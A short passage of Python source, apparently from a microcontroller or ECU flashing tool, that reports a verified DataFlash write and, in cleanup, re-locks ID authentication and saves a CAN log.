                    f"DataFlash write completed and verified ({write_stats['blocks_written']} blocks, "
                    f"erased {write_stats['blocks_erased']}, {elapsed_s:.1f} s).",
                )
            )
            return report
        finally:
            if idauth_unlocked:
                with contextlib.suppress(Exception):
                    fpke_idauth(link, b"\x00" * 16)
            with contextlib.suppress(Exception):
                link.save_can_log(can_log_path)
